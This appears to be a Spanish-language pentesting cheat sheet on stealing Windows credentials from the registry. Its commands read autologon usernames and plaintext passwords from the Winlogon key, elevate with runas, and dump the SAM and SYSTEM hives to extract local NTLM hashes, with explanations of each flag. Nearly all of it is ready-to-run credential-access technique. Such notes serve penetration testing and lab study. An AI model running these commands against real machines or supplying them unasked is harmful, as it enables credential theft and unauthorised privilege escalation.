# Reg — registro de Windows

Consultas al registro de Windows: credenciales en Winlogon y volcado de SAM/SYSTEM.

## 2. Credenciales guardadas en el registro

Windows guarda el usuario y la contraseña del último inicio de sesión en el registro:

```
reg query "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon"
```

Consulta solo de un valor concreto (más limpia):

```
reg query "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName
reg query "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
```

- `/v <nombre>` → devuelve únicamente ese valor en vez de toda la clave.

Salida relevante:

```
DefaultUserName    REG_SZ    notadmin
DefaultPassword    REG_SZ    P@ssw0rd!
```

Con esas credenciales elevamos:

```
runas /user:<dominio>\<usuario> cmd.exe
```

## 3. Volcar el SAM y el SYSTEM (hashes locales)

Siendo administradores, copiamos fuera de la máquina el par de claves necesario para extraer los hashes NTLM de los usuarios locales. Requiere privilegios de admin (o `SeBackupPrivilege`).

En una shell de cmd:

```
reg save HKLM\SAM C:\Users\Administrator\Desktop\SAM
reg save HKLM\SYSTEM C:\Users\Administrator\Desktop\SYSTEM
```

- `reg save <clave> <archivo>` → vuelca una clave del registro a un fichero binario. Necesita administrador.
- `HKLM\SAM` → base de datos con los hashes de las contraseñas de las cuentas locales.
- `HKLM\SYSTEM` → contiene las claves con las que el SAM está cifrado; sin ella no se puede leer.
